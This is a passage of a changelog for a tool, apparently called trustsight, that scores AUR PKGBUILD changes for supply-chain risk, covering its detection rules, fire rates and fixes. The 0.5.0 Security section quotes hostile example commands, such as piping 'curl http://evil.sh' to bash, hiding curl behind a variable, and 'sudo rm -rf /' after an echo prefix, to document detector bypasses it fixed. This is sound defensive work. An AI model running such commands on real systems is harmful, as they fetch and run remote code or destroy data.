  rule that stops detecting fails at generation time, and a fixture whose
  label was hand-reconciled (R004/R009/R025/R026/R027/R039/R059/R128/R129/R130)
  can no longer be silently clobbered by a regenerate.

### Fixed

- **`depends+=` was invisible to the dependency rules.** Accumulated
  dependency declarations were never parsed as declarations, so a recipe
  that appended to `depends` cold showed no finding at all. The generator
  now keeps `evasion-depends-via-plus-eq` filed as an open gap (novelty
  rules are DB-backed and silent under the gates' cold DB) rather than
  pretending the parse gap is closed.

## [0.11.0] - 2026-07-30

### Added

- **`inspect` output redesigned.** Single Panel with "Rules Triggered" header, Score/Risk at bottom, `--score`/`--risk` independent flags.
- **`review` `--risk` flag.** Coloured border by risk level and Risk row.
- **Dedicated "Files changed" section** in both review and inspect, showing each file with `+`/`~`/`-` prefix.
- **`override wizard <package>`** command. Interactive rule suppression per package.
- **R081 (foreign package manager in install hooks) and R082 (shell obfuscation density ≥3 patterns) graduated from experimental** to enabled by default. Zero false positives on a 3243-diff benign corpus.

### Changed

- **`src/trustsight/analysis.py` (1080 lines) refactored** into `analysis/` package: `base.py`, `build.py`, `dependencies.py`, `maintainer.py`, `pipeline.py`, `structural.py`, `temporal.py`.
- **`src/trustsight/cli.py` (2035 lines) refactored** into `cli/` package: `admin.py`, `app.py`, `display.py`, `forget.py`, `history.py`, `inspect.py`, `list_cmd.py`, `review.py`.
- **`python-cryptography` promoted** from optdepends to hard dependency (resolves namcap warnings about uninstalled `cryptography` module at runtime).
- **`packaging/aur/README.md`** corrected: `python-tldextract` is in the `extra` repository, not the AUR.

### Fixed

- **`fetch_metadata(on_progress=...)` signature mismatch.** The `review` command passed an `on_progress` callback to `fetch_metadata()` but the function did not accept it, crashing with `TypeError` when the metadata-dump download path was taken. Added the `on_progress` parameter to `fetch_metadata()`.
- **Nested parameter expansions** in PKGBUILD variables now resolve correctly via brace-depth tracking.
- **`__seed__` sentinel** excluded from user-facing database queries. Unanalyzed packages show `-` instead of stale seed-derived scores.
- **Version display** contract enforced: `None` shows as `-`, unresolvable strings as `"unresolved"`, across all CLI output paths.
- **Conftest fixture conflict** resolved.

## [0.10.0] - 2026-07-29

### Added

- **Regression tests** for metadata-dispatch bugs (first-run sentinel, repo
  warnings in metadata path, cross-referencing repos, deduplication).
  7 new tests in `tests/test_cli.py`.
- **`optdepends`** for `python-cryptography` and `pyalpm` in
  `packaging/aur/PKGBUILD`.
- **Line mapping for findings.** `map_diff_lines()` maps diff line indices to
  file names and line numbers.  Findings from `apply_rules()` now carry
  `file`/`line` context propagated through `ScoreEntry` and `PackageFact`.
- **Per-file change tracking.** `DiffSummary.file_changes` lists every changed
  file with its status (`added`/`removed`/`modified`), excluding `.SRCINFO`
  and `.gitignore`.
- **Corpus analysis adapter.** `analyze_package_text()` analyzes raw old/new
  PKGBUILD text via `difflib.unified_diff`, enabling the full-AUR corpus
  pipeline (no git repository required).

### Changed

- **`get_installed_from_repo()`** rewired from `pacman -Q --repo` (which
  missed packages not tracked as repo-origin) to `pacman -Sl <repo>` +
  `pacman -Q`.  The old approach only found packages whose `pacman -Q` shows
  an explicit repository name; the new one lists the repo's contents via
  `-Sl` and cross-references with `-Q`.
- **Discovery for `review`** replaced AUR RPC calls with the local
  metadata-dump snapshot (`full-aur-meta.json`, from `full_aur/metadata.py`).
  Installed versions are compared against snapshot versions via `vercmp`
  instead of per-package AUR RPC `info` queries. Falls back to the RPC on
  failure.
- **Repo warnings** split into two distinct messages: `repo 'X' does not
  exist` (when `pacman -Sl` fails) and `repo 'X' exists but no packages from
  it are installed` (when the repo exists but `-Q` finds nothing).
- **`_get_installed_packages()`** now correctly cross-references repo
  packages and foreign packages, respecting `--repo`, `--foreign`, and
  `--all-repos` flags.  Previous implementation only collected foreign
  packages when a repo was specified.
- **First-run sentinel.** `_discover_packages()` returns `(None, 0)` on the
  first metadata fetch so that `review()` does not emit a duplicate
  "No outdated packages found" message.
- **Python >=3.11 required.** `requires-python` bumped from `>=3.10` to
  `>=3.11`. The `tomli` compat shim (`src/trustsight/_toml.py`) and its
  conditional dependency in `pyproject.toml` are removed. All imports use
  stdlib `tomllib`.
- **CI matrix** drops Python 3.10.


### Fixed

- **All 3 namcap warnings** resolved by removing the `tomli` dependency and
  adding `optdepends`.

### Removed

- **`watch` command.** Removed in favour of running `trustsight baseline
  build` via cron. The `baseline build` command already handles incremental
  updates (diff + process changed) when a prior metadata snapshot exists.
  Use `--json` for machine-parseable cron output.
- **`src/trustsight/_toml.py`** removed along with the `tomli` fallback for
  Python 3.10.

## [0.10.1] - 2026-07-29

### Added

- **`forget` command.** `trustsight forget <package>...` removes packages from
  the local database. Supports `--prune` (remove packages not in the AUR),
  `--dry-run` (preview without deleting), and `--yes` (skip confirmation).
  Cascading deletes across 7 database tables. Documented in
  `docs/reference/cli.md`.
- **AUR verification on `inspect`.** The `inspect` command now verifies a
  package exists in the AUR before analysis, with graceful fallback to cached
  local data when the AUR RPC is unreachable.

### Fixed

- **Nested parameter expansion in PKGBUILD variables.** The resolver now
  handles constructs like `${srcdir}/${pkgname}-${pkgver}` by recursively
  expanding nested variable references. `resolve_expansions()` and supporting
  helpers (`_expand_one()`, `_glob_to_regex()`, `_strip_affix()`) added to
  `tokenizer.py`. 20 regression tests.
- **`__seed__` sentinel leaking into listings.** The synthetic `__seed__`
  package (used for first-run detection) no longer appears in `list` output
  or other user-facing queries. `get_package_id()` and `get_package()`
  return `None` for reserved names; `upsert_package()` raises `ValueError`.
- **Unanalyzed packages showing `0/100 Low`.** The `inspect` and `review`
  commands now display `-` for score and risk when a package has
  not yet been analyzed, instead of misleading `0/100 Low`.
- **Empty version strings shown as `unresolved`.** Version strings that do
  not match the plausible-version regex (e.g. unresolved PKGBUILD variables)
  display as `unresolved` in all output paths.

### Changed

- **Test fixture import resolution.** `tests/conftest.py` inserts `src/` into
  `sys.path` so that pytest can resolve `trustsight` imports without relying
  on the installed package.

## [0.9.0] - 2026-07-28

### Removed

- **LLM integration.** `src/trustsight/llm.py` deleted; verdicts are now
  entirely deterministic using rule-specific templates in `verdict.py`.
  `openai>=1.0` and `[project.optional-dependencies] ollama` removed from
  `pyproject.toml`. The `--simple` flag on `review`/`inspect`, the `config
  setup` command, the `[llm]` config section, and the `TRUSTSIGHT_API_KEY` /
  `TRUSTSIGHT_BASE_URL` environment variables are all removed.

### Changed

- **Verdicts now deterministic.** Each rule description includes its rule ID
  in brackets, e.g. `"maintainer changed to 'bob' [R071]"`. The
  `fallback_verdict()` function renders from a `_TEMPLATES` registry keyed by
  `rule_id`, falling back to `entry.reason` if no template exists.

- **FATAL verdict punctuation.** The second sentence now begins with a capital
  letter for readability.

- **Packaging.** LLM optdepends (`python-openai`, `ollama`) removed from
  `packaging/aur/PKGBUILD` and `.SRCINFO`.

### Fixed

- **All 12+ documentation files** swept of LLM references. `--verbose` added
  to the commands table in `README.md`.

## [0.8.0] - 2026-07-27

### Added

- **Full-AUR corpus builder.** `trustsight baseline build` fetches the AUR
  metadata archive, downloads PKGBUILDs via cgit with snapshot tarball
  fallback, runs the full analysis pipeline, and persists results. Progress
  is saved every 1000 packages for `--resume`. `trustsight baseline import`
  merges a signed corpus artifact into the local database. `trustsight watch`
  polls the AUR metadata on a configurable interval and analyses only the
  changed packages, optionally firing alert hooks.

- **Property stability tracking.** Eleven per-package, per-key property
  dimensions are recorded on every analysis with a SHA-256 value hash and
  a `stable_for_n` counter (accumulates on identical observations, resets on
  change). Feeds longitudinal rules R094-R102.

- **Canonical reproducible serialisation.** `canonical_artifact_bytes()`
  produces byte-identical output from the same corpus inputs. The signed
  payload records the ruleset version, scorer version, and corpus cutoff
  in a deterministic manifest.

- **ed25519 artifact signing.** `build_artifact` accepts `--sign KEY`.
  `import_baseline()` verifies against the shipped public key and refuses
  unsigned artifacts by default (`--allow-unsigned` for local builds).

- **`config setup` interactive wizard.** Walks through provider choice
  (openai, ollama), endpoint, API key (masked), model name, and connection
  test.

- **`--simple` flag** on `review` and `inspect` to skip the LLM verdict.

- **First-run welcome banner.** Shown on first `review` when the novelty
  seed is imported, printing config path, database path, and next-step
  suggestions.

- **`config set` extended.** `model`, `timeout`, and `provider` keys now
  accepted alongside `api_key` and `base_url`.

### Changed

- **TemporalContext unifies both analysis paths.** The git-based and
  corpus-based paths share a single `TemporalContext` parameter that declares
  the clock source (`git_commit`, `aur_metadata`, `observation_history`)
  rather than deriving timestamps internally. The clock source is recorded on
  every `PackageFact` as `temporal_source`.

- **`history` suggests `inspect` for unanalysed packages.** Instead of
  `"not found in history"`, now says `"Run 'trustsight inspect X' first."`

### Fixed

- **LLM verdict always used in `inspect`.** Previously called
  `fallback_verdict()` unconditionally instead of `generate_verdict()`.
- **API exceptions and suppressed verdicts now logged at `warning` level.**
  Previously `debug` made them invisible.

## [0.7.2] - 2026-07-27

### Added

- **New CLI commands.** `trustsight list` lists all packages tracked in the
  database with their latest score, risk, version, and maintainer.
  `trustsight status` shows database health statistics (packages tracked,
  total analyses, effective observations, dependency corpus status).

- **Database maintenance commands.** `trustsight db check` runs `PRAGMA
  integrity_check`. `trustsight db vacuum` reclaims disk space from deleted
  rows. `trustsight db backup` creates a safe online backup via
  `sqlite3.backup()` without stopping the application.

- **AUR RPC response cache.** A new `aur_cache` table stores AUR version
  lookups so repeated reviews do not re-query the AUR server. Config key
  `[discovery] cache_ttl_minutes` controls freshness (default: 60 minutes;
  set to 0 to disable).

- **`inspect --verbose` flag.** Threaded through to both the rich and plain
  output paths. In JSON mode it includes the score breakdown in the output.

- **`PRAGMA busy_timeout=5000`.** The database connection now retries locked
  writes for 5 seconds instead of raising `OperationalError: database is locked`
  immediately.

### Changed

- **Pipelined analysis and LLM verdicts.** The batch-review path replaced its
  serial analysis loop with a `ThreadPoolExecutor` where each task runs
  `analyze_package()` followed immediately by `_verdict_for()` in the same
  thread. Analysis and LLM calls now overlap across workers instead of running
  strictly sequentially, reducing wall time by roughly
  `min(total_analysis, total_llm)` seconds.

- **AUR RPC queries are cached.** `get_aur_package_info()` checks the local
  cache before making HTTP requests; only packages not in cache (or whose
  cache entry has expired) reach the AUR server.

### Fixed

- **`_run_analysis_loop()` output indentation.** The rich-table and plain-text
  output branches were nested inside `if json_output:` (after its `return`),
  making them dead code. Restructured into a clean three-way branch.

## [0.7.1] - 2026-07-27

### Added

- **Database schema migration for `current_maintainer`.** A migration step
  (`_migrate` + `_ADDED_COLUMNS`) now safely adds columns that were introduced
  after the initial schema shipped. Existing databases created before
  `current_maintainer` existed will have it added on the first run, fixing a
  crash on upgrade.

- **Concurrent prefetch of AUR repositories.** The batch-review path clones or
  fetches all package repos in parallel before beginning analysis, so the
  network latency of 20 sequential fetches no longer dominates the runtime.

- **AUR RPC helpers.** `get_aur_package_info` and `get_aur_latest_versions`
  batch-query the AUR RPC interface, replacing individual per-package lookups
  and reducing network round-trips.

- **Drift detection for shipped rules.** `drifted_shipped_rules()` compares the
  on-disk `rules.toml` against the shipped template, flagging when a rule
  definition has drifted from the canonical copy.

- **`diff_truncated` field on `PackageFact`.** Marks analyses where the diff
  was truncated, so the report can indicate the change was only partially
  examined.

- **`_prefetch` uniqueness invariant.** An assertion guarantees that
  `_prefetch` receives unique package names, preventing redundant parallel
  clones.

- **Test fixtures shared via `conftest.py`.** `SHARED_RULES` (R001-R013) and
  `SHARED_CONFIG` (five top-level keys) are now defined once and imported by
  `test_analysis.py`, `test_rules.py`, `test_scenarios.py`, and
  `test_scoring.py`, removing 173 lines of duplication across four test files.

### Fixed

- **IDN homograph false positive.** `has_homograph()` no longer flags
  single-script labels containing non-ASCII Latin letters or combining marks.
  Only mixed-script labels are confusables per UTS #39 Highly Restrictive.
  Legitimate IDNs like `münchen.de` and `café.fr` are no longer reported.
  The `_latin_with_combining_marks()` helper was removed entirely.

- **PKGBUILD `check()` function.** Now builds a venv with
  `--system-site-packages`, installs the built wheel, and runs pytest
  (excluding `test_fetcher.py` and `test_rebaseline.py`). The previous bare
  `python -m pytest` call failed against an uninstalled source tree.

### Changed

- **Thread-local connection caching.** Database connections are cached per
  thread and per database path rather than opened per query. The hot paths
  issue thousands of small reads; opening a connection once instead of per
  query reduces overhead from ~0.35ms to effectively zero on repeat use.

- **`_is_current` uses HEAD commit time as fallback.** When no marker file
  exists (clones from earlier versions), the local HEAD commit time is compared
  against `upstream_mtime`. This eliminates a redundant `git fetch` for every
  package whose clone is already up to date, cutting the batch-review wall
  clock from ~2min to ~3s for a 19-package run.

- **`_ensure_init` runs init once per process.** `ensure_default_configs()` and
  `init_db()` are now called at most once per process via a module-level guard.
  Previously they ran on every `analyze_package()` call, adding ~100-200ms per
  package.

- **R066 (`_package_is_new`) capped at 100 commits.** The brand-new-package
  check previously walked the entire DAG to find the root commit. Packages with
  more than 100 commits are now skipped (they are definitionally not new),
  eliminating full-history walks that cost ~30-50s for packages with thousands
  of commits.

- **Lazy `__version__` loading.** The version string is now loaded via PEP 562
  `__getattr__` instead of `importlib.metadata.version()` at import time,
  avoiding a 46ms penalty on every `import trustsight`.

- **Pattern cache in `rules.py`.** Compiled regex patterns are cached across
  diffs, avoiding repeated `re.compile` calls that dominated the diff-analysis
  hot path.

- **Typosquat detection uses `top_dependency_pairs()`.** The rank-and-compare
  loop now fetches name-count pairs in a single query instead of running one
  query per candidate, fixing a performance regression on large databases.

### Removed

- **Dead code and duplicate patterns.** `parse_srcinfo_with_pkgbase` (uncalled)
  and several unreachable lines in `srcinfo.py` were removed.
  `_PINNING_ORDER` was unified in `buckets.py`; `risk_level()` is now the
  single source of truth across all callers.

- **Tracked documentation artifacts.** Documentation JSON files committed by a
  prior zensical run are removed from the index and gitignored.

### Style

- **Ruff E402 violations resolved.** `log = logging.getLogger(__name__)` was
  moved below all imports in `analysis.py` and `llm.py`. Exception handlers in
  `override.py` were narrowed from `except BaseException` to `except Exception`.

### Documentation

- **Docstrings added to all 124 functions** across 19 source files, covering
  every public and private function including inner closures.

### Build

- **`.gitignore` updated for makepkg artifacts.** `packaging/aur/pkg/`,
  `packaging/aur/src/`, `*.tar.gz`, and `*.pkg.tar.*` are now ignored.

## [0.7.0] - 2026-07-26

### Added

- **Temporal context rules (R065-R067).** Three new code-emitted rules that
  inspect git commit timestamps on the AUR repository rather than diff content.
  All are on by default with no config toggle.

  | Rule | Name | Severity | Condition |
  |------|------|----------|-----------|
  | R065 | Very Recent Update | INFO (w 0) | HEAD commit < 72 h old |
  | R066 | Brand New Package | INFO (w 0) | First AUR commit < 30 days old |
  | R067 | Stale Package Revived | MEDIUM (w 15) | Gap to last analyzed commit > 365 days |

- **Install, build, and maintainer rules (R068-R073).** Six new code-emitted
  rules that inspect install hooks, GPG verification removal, build environment
  subversion, maintainer takeovers, capability density, and release cadence.

  | Rule | Name | Severity | Category | Condition |
  |------|------|----------|----------|-----------|
  | R068 | Install Hook Present | INFO (w 0) | context | PKGBUILD declares install= or diff touches *.install |
  | R069 | GPG Verification Removed | HIGH (w 25) | integrity | validpgpkeys populated before, empty/absent after |
  | R070 | Build Environment Subversion | HIGH/MEDIUM (w 25/15) | build | LD_PRELOAD/LD_LIBRARY_PATH (HIGH) or CFLAGS/LDFLAGS/MAKEFLAGS/PATH (MED) set inside build fn |
  | R071 | Untrusted Maintainer Takeover | HIGH (w 25) | maintainer | maintainer changed + new maintainer globally novel |
  | R072 | Capability Density Anomaly | INFO (w 0) | meta | rule hits span 3+ distinct categories |
  | R073 | Accelerated Release Cadence | metadata (never scored) | temporal-metadata | HEAD has 3+ ancestors in the last 24 h |

  All R068-R073 are always on, gated only by diff content or database
  maturity rather than an experimental flag.

- **Naming and dependency-set rules (R074-R075).** Two new code-emitted rules
  that detect package-name typosquatting and aggregate dependency-set expansion.

  | Rule | Name | Severity | Category | Condition |
  |------|------|----------|----------|-----------|
  | R074 | Package-Name Typosquat | HIGH (w 25) | naming | name within edit-distance 2 of a far-more-popular package, not a variant |
  | R075 | Dependency-Set Expansion | MEDIUM (w 15) | dependency | diff adds 3+ deps whose count x mean-rarity exceeds gate |

  Both are always on, gated only by a cold-start maturity check.
  R074 uses seed popularity data and requires a warmed database;
  R075 is fully corpus-calibratable.

- **Fire rates measured for R068-R075.** Measured against the 3246-diff
  benign corpus. R068 (20.95 %), R069 (0.03 %), R070 (0.25 %), R072 (15.87 %),
  R074 (1.12 % package-scan), R075 (0.34 %). All scored rules pass the 30 %
  gate. R071/R073 require live git history and are marked TBD in fire-rates.md.

### Fixed

- **Crash bugs in the analysis pipeline and CLI.** Seven fixes that prevented
  the tool from crashing on unusual package states or missing dependencies:

  | ID | Issue | Fix |
  |----|-------|-----|
  | B1 | `pygit2.GitError` raised `NameError` at runtime because pygit2 was not imported in `analysis.py` | Added `import pygit2` (not just a type stub) |
  | B2 | `generate_diff` crashes on stale commit OIDs that produce `None` commits | Guard against `None` before accessing `.tree` |
  | B3 | `get_head_commit` propagates `GitError` for empty/unborn repos | Wrapped in try/except, returns `""` on failure |
  | B4 | One bad package in a batch aborts the entire scan | Per-package try/except around `analyze_package` in CLI loop |
  | B5 | Tool crashes on startup when `rich` is not installed | Guard `console()` and all fallback paths with `HAS_RICH` checks |
  | B6 | Seed-import message leaks into JSON stdout with `--json` | Pass `quiet=True` to `maybe_auto_import_seed` in JSON mode |
  | B10 | `_simple_vercmp` compares version parts lexicographically (e.g. `9` > `10`) | Parse as integers before comparison |

- **`python -m trustsight` support.** Added `src/trustsight/__main__.py` so the
  tool works with `python -m trustsight` in addition to the installed script.

## [0.6.1] - 2026-07-25

### Changed

- **Eight experimental rules promoted to enabled by default.** D001, D002, D003,
  D004, R061, R062, R063, and R064 now default to `true` in both the config
  template and the code fallback.  Users who already have an
  `[experimental_rules]` section in their `config.toml` are unaffected and keep
  their existing setting; users without the section pick up the new defaults
  automatically.

  Fire rates (false-positive rates on the 3246-diff benign corpus) that
  justified the promotion:

  | Rule | Severity | Rate | Fires |
  |------|----------|------|-------|
  | D001 | HIGH | 0.15 % | 5/3246 |
  | D002 | HIGH | 0.00 % | 0/3246 |
  | D003 | MEDIUM | 0.46 % | 15/3246 |
  | D004 | HIGH | 0.00 % | 0/3246 |
  | R061 | HIGH | 0.22 % | 7/3246 |
  | R062 | HIGH | 0.09 % | 3/3246 |
  | R063 | HIGH | 0.00 % | 0/3246 |
  | R064 | MEDIUM | 0.03 % | 1/3246 |

  See [Fire Rates](reports/fire-rates.md) for the full reference.

- **Baseline regenerated** with the new defaults.  The eight rules now appear
  in per-stratum fire-rate records.  Aggregate metrics (`zero_pct`, `p95`)
  shifted slightly as expected; the baseline is the new reference.

### Added

- **Fire Rates documentation page** (`docs/explanation/fire-rates.md`).
  Explains how fire rates are measured, the two corpora, the 30 % demotion
  gate, and per-rule tables for core, expanded, D-series, and build-function
  rules.

## [0.6.0] - 2026-07-25

### Added

- **Four more supply-chain rules**, all off by default, each measured against the 3246-diff benign corpus before being designed. **D004 0.00 %, R062 0.09 %, R063 0.00 %, R064 0.03 %.**
    - **D004 (HIGH)** `provides`/`replaces` claims an established package unrelated to this one, installing it in front of the real thing. Variants (`htop-vim` → `htop`) and siblings (`linux-cachyos` → `linux-headers`) are suppressed, but a shared *ecosystem* prefix is not: `python-evil` claiming `python-requests` still fires, because thousands of unrelated packages share `python-`. "Established" is `pacman -Slq`, falling back to `observation_count`.
    - **R062 (HIGH)** a `.install` hook that fetches or performs a privileged operation. Hooks run as root at install time. Needed no new parsing: `generate_diff()` already includes `*.install` patches and `_classify_enclosing_function()` recognises `post_install()` like any other function.
    - **R063 (HIGH)** a patch applied from a URL, an absolute path, or process substitution.
    - **R064 (MEDIUM)** a `source=` URL downgraded from `https` to `http`. `extract_source_array_urls()` gained a `side` parameter so both sides of the diff can be compared.
- **D-series dependency-graph rules**, closing part of the documented build-dependency blind spot. All are **off by default** under a new `[experimental_rules]` config section, so `baseline.json` is unaffected until they are deliberately enabled.
    - **D001 (HIGH)** novel dependency: a name never observed anywhere in the AUR. Backed by a new `dependency_names` table seeded from every dependency entry **plus every package name and `provides` alias**, without which a real package that nothing else depends on would read as novel. Silent on an unseeded database rather than flagging everything.
    - **D002 (HIGH)** typosquatted dependency, e.g. `openss1` for `openssl`. Refines D001 and is reported in its place.
    - **D003 (MEDIUM)** `makedepends` gains a network-capable tool, so the build can fetch code no checksum covers.
- **R060 is now INFO (weight 0) and on by default.** It fires on 21.4 % of benign diffs because maintainers rewrite build functions routinely, and no narrowing reaches triage quality: restricting to an unchanged `pkgver` still leaves 11.6 %, and the "version bump that also edits `build()`" case it was proposed for is 9.8 %. At weight 0 it reports context to a reviewer without touching any score.
- **R061 (HIGH)** a download inside a build function whose URL is absent from `source=()`. Off by default.
- `scripts/generate_seed.py` records dependency names from the `.SRCINFO` it already reads, so seeding costs no extra I/O. `normalize_dependency` is shared with the runtime lookup: were the two to normalise differently, every query would miss and every dependency would look novel.
- `tokenizer.resolve_added_lines()` returns resolved lines with positions intact, so a rule can still resolve variables *and* know its enclosing function. Resolution alone discards that.
- The bundled seed is regenerated and now carries **209,909 dependency names** alongside 179,956 URLs and 35,903 maintainers. `seed.db.gz` grows from 13.0 MB to 19.9 MB.

  Fire rates against the 3246-diff benign corpus, so these are false-positive rates: **D001 0.15 %, D002 0.00 %, D003 0.46 %, D004 0.00 %, R061 0.22 %, R062 0.09 %, R063 0.00 %, R064 0.03 %, R060 21.4 %**. R060 is the outlier by design, marking any edit to a build function; at weight 5 it cannot reclassify a package alone but it moves benign p95 more than the other four together, so it deserves a separate decision from the rest.

### Fixed

- **`_EXPERIMENTAL_DEFAULTS` in `analysis.py`.** `load_config()` reads the user's `config.toml` verbatim and never merges new defaults in, so an existing install would never have seen `[experimental_rules]` and R060 would have been dead for every upgrade. Defaults now live in code, with the config file overriding them.
- **D004 did nothing when enabled on its own.** It shared a guard clause that only tested D001-D003, so the whole dependency block returned early unless one of those was also on. Covered by a test that enables each rule in isolation.
- **The dependency extractor read shell code as dependency names.** An unbounded fallback for unquoted array entries pulled `if`, `[[`, and `!` out of a `package()` body, and comments inside dependency arrays contributed every word of the note (`required`, `because`, `disabled`). Together these put D001 at 5.95 % against a true rate of 0.15 %. Array termination is now quote-aware and bounded, tokens are validated against the Arch package-name grammar, and comments are stripped.
- **`resolve_added_lines()` shifted every line after an assignment.** It zipped its output against `tokenize_and_resolve()`, which omits assignment lines, so any added assignment made the two sequences different lengths. An array header could vanish and a rule scoped to `build()` could be handed the wrong function. Substitution is now applied per line from a shared variable table, which `tokenize_and_resolve()` also uses so the two cannot diverge.
- **The release workflow could not commit its result.** The `Commit to the default branch` step failed with `fatal: not in a git directory`, despite `actions/checkout` having run `git init` in the workspace normally. Rather than fight the container's git, the workflow is now split: `makepkg` work (checksum, `--verifysource`, `--printsrcinfo`) runs in the Arch container and hands `PKGBUILD` and `.SRCINFO` over as an artifact, and a second job on the standard runner does the commit. `include-hidden-files` is set on the upload, since `.SRCINFO` is a dotfile and would otherwise be silently dropped. A `concurrency` group stops two releases racing on the same branch.
- **`packaging/aur/PKGBUILD` carried the wrong checksum.** Because the release workflow never completed, `pkgver` had been bumped to 0.5.1 while `sha256sums` still held the v0.5.0 tarball's hash, so `makepkg -si` failed validation for anyone following the documented install. Corrected to the real v0.5.1 hash and verified with `makepkg --verifysource`; `.SRCINFO` regenerated to match.

## [0.5.1] - 2026-07-25

### Added

- `.github/workflows/release-pkgbuild.yml`: on a `v*` tag, downloads the generated source tarball, computes its sha256, and writes `pkgver`, `pkgrel`, and `sha256sums` into `packaging/aur/PKGBUILD` on the default branch, regenerating `.SRCINFO` with `makepkg --printsrcinfo`. The PKGBUILD shipped to users therefore never carries `SKIP`. The checksum is validated with `makepkg --verifysource` before the commit, so a wrong hash fails the release rather than reaching a user.

  The update lands on the default branch and the tag is never moved. GitHub generates the tarball from the tree the tag points at, so amending the tag would change the tarball and invalidate the checksum just computed.

### Fixed

- `packaging/aur/.SRCINFO` was stale: it declared `pkgver = 0.3.0`, an all-zero `sha256sums`, and omitted the `python-typer` dependency the PKGBUILD requires. Regenerated, and now kept current automatically by the release workflow.

## [0.5.0] - 2026-07-25

### Added

- `scripts/build_corpus.py --from-manifest`: rebuilds the exact corpus recorded in `corpus.lock` instead of re-selecting packages by AUR popularity. Fetches only the branches named in the lock into an empty bare repo, so reconstruction takes minutes rather than requiring a full clone of the AUR monorepo. This is what lets CI materialise the corpus, which is gitignored and therefore never present on a fresh checkout.

### Security

- **A message prefix disabled every scoped rule.** Any line starting with `echo`/`printf`/`msg`/ followed by a quote was classified as an inert "message" in its entirety, but a shell line does not end at its first command. `echo "x"; sudo rm -rf /` scored 0 where `sudo rm -rf /` scored 40, so a seven-character prefix switched off R009 (CRITICAL), R010, and R011. Message context now requires the line to contain no command separator (`;`, `&`, `|`) or substitution (`$(`, backtick).
- **Line continuations bypassed the CRITICAL pipe-to-shell rules.** Rules match one line at a time, so splitting `curl http://evil.sh | bash` across a trailing backslash left R001/R002 with only a `curl \` fragment, dropping the score from 65 to 25. Continuations are now joined into one logical line before matching, for both the raw and resolved paths.
- **Variable resolution never ran inside function bodies.** The tokenizer's assignment pattern was anchored at `^(\w+)=`, so any indented assignment (that is, every assignment inside a function) was skipped and the variable table stayed empty. `C=curl` followed by `$C http://evil.sh | bash` resolved to nothing and defeated every rule matching resolved strings, scoring 20 against a baseline of 65. Assignments are now recognised when indented and when introduced by `local`/`export`/`declare`/`readonly`/`typeset`.
- **One-line function bodies escaped function scoping.** `package() { curl evil | bash; }` was classified before the depth counter advanced, so the line read as `other` and `function_body`-scoped rules skipped it; the counter was also left raised for everything that followed.
- **`..` passed package-name validation and could delete the cache root.** `_VALID_PKG_NAME` accepted `.` and `..`, so `repo_path("..")` resolved to the parent of the repo cache, which `clone_or_fetch` then passed to `shutil.rmtree` when it failed to open as a repository. Both names are now rejected, and `repo_path` additionally asserts the resolved path is directly inside the cache root.
- `discovery.fetch_package_info` interpolated the package name straight into the RPC query string; an unescaped `&` or `#` could inject or truncate parameters. It now uses `urlencode`, matching `get_aur_latest_versions`.

### Fixed

- **Mirror Integrity Check never ran.** The `Alert on failure` step's script block was mis-indented, making `mirror-check.yml` unparseable; every run failed during workflow startup. The workflow now also reconstructs the corpus before verifying it, rather than assuming a directory that cannot exist in CI.
- **Corpus Drift Detection failed with `Corpus not found`** for the same reason, and now rebuilds the corpus from the lock first (caching the fetched AUR objects).
- **Corpus diffs were not reproducible across machines.** `git` scales the abbreviation length in `index <old>..<new>` lines to a repository's object count, so a sparse clone emitted 7-character hashes where the full mirror emitted 12: byte-different diffs for identical commits, invalidating `corpus_content_sha256`. `core.abbrev` is now pinned to 12 and recorded in the lock.
- **Overlapping strata double-counted diffs.** A package matching two strata (`python-foo-git` matches both `lang_ecosystem` and `vcs_git`) was walked once per stratum, and both entries were kept, inflating per-stratum fire rates. Entries are now deduplicated at lock-write time, keeping the last stratum to match the overwrite order the corpus on disk already had. `corpus.lock` drops from 3332 to 3246 entries with no change to the corpus itself.
- `corpus.lock` recorded `strata_file` as an absolute path from the generating machine.
- Drift reports are no longer passed through a `GITHUB_OUTPUT` heredoc, whose delimiter could be forged by diff content and whose payload could exceed the 1 MB output limit. Both workflows also suppress duplicate issues instead of filing one per run.

### Documentation

- `re-baselining.md` described behaviour `rebaseline.py` does not have: it does not check out the corpus, does not validate CI gates, and reports no `p5`/`p50`. Strata are package shapes, not `benign`/`malicious`/`synthetic`. Corrected, and the required corpus-reconstruction step added.
- `writing-a-rule.md` referenced a `--check-fire-rate` flag that does not exist, and the wrong corpus path.
- Installation is now documented as a single path: `git clone` from GitHub plus `makepkg -si` against the in-repo PKGBUILD. The pipx and `pip` routes have been removed, and the docs note that the package is not yet published to the AUR.
- `rules.md` documented a bare function header as the only header behaviour, and did not mention that continuations are joined before matching. Both corrected, along with the qualification that `message` context requires the line to be only a message.
- `cli.md` listed `scope-contradiction` as an error; it is now a warning.

## [0.4.1] - 2026-07-25

### Added

- `--json` flag on all commands for machine-readable output.
- PKGBUILD build+install CI workflow using `archlinux:latest` container.
- AUR install instructions in README and getting-started guide.

### Changed

- CLI migrated from `argparse` to `typer`: auto-generated `--help`, type-annotated callbacks, `--json` flag per command. Entry point renamed from `main` to `app`.
- CLI tests updated from `patch(sys.argv)` pattern to `typer.testing.CliRunner`.
- Documentation tests parse typer patterns (`add_typer`, `@command`) instead of argparse `add_parser`.

### Fixed

- Mirror-check CI now triggers on `push` for corpus.lock and benign-corpus changes.

## [0.4.0] - 2026-07-25

### Added

- Multi-repo and foreign package discovery: new `--repo`, `--foreign`, `--all-repos` flags for `trustsight review`. Packages can be scanned from specific local repositories, all auto-detected local repos (excluding official ones), and/or foreign packages. Config-driven defaults via new `[discovery]` section in `config.toml`.
- `vercmp`-based version comparison for accurate detection of outdated packages (replaces string inequality).
- Graceful fallback to string comparison when `vercmp` binary is missing.

### Changed

- Python requirement lowered from `>=3.12` to `>=3.10`. `tomllib` usage replaced with a `tomli` fallback shim for 3.10 compatibility.
- CI matrix expanded to test Python 3.10 through 3.14.
- Catastrophic backtracking detection threshold raised (`_BACKTRACK_REPS` 18 -> 22) to remain effective on Python 3.12+ optimized regex engine.

## [0.3.1] - 2026-07-24

### Fixed

- Verdict text no longer printed to stdout during `review` for every package (stray `print(result)` in `generate_verdict_stream` non-streaming path)
- Stale `~/.pyenv/shims/trustsight` shadowed pipx install, causing `trustsight -v` to report 0.1.0 instead of the actual installed version

### Added

- `-v` / `--version` CLI flags via `importlib.metadata.version()`
- Graceful `KeyboardInterrupt` handling: clean `Interrupted.` message and exit code 130 instead of an SSL/httpx traceback

### Changed

- `-h` help now includes config subcommands section (`config show`, `config set`, `config sync-rules`) and usage examples

## [0.2.2] - 2026-07-24

This release fixes a critical false positive in R013 that could score benign
